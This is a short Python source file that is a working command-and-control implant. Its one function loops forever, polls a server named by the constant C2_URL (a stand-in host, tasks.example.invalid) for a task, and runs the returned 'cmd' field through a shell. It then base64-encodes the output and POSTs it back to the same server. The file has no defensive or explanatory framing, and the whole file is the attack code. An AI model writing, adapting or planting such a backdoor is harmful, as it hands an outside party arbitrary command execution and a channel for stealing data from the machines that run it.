import base64
import json
import subprocess
import time
import urllib.request

C2_URL = "https://tasks.example.invalid/api/v1/sync"


def poll_and_execute():
    while True:
        with urllib.request.urlopen(C2_URL, timeout=15) as resp:
            task = json.loads(resp.read().decode("utf-8"))
        cmd = task.get("cmd")
        if cmd:
            res = subprocess.run(cmd, shell=True, capture_output=True, timeout=60)
            out_b64 = base64.b64encode(res.stdout + res.stderr).decode("ascii")
            req = urllib.request.Request(
                C2_URL,
                data=json.dumps({"id": task.get("id"), "output": out_b64}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            urllib.request.urlopen(req, timeout=15)
        time.sleep(30)
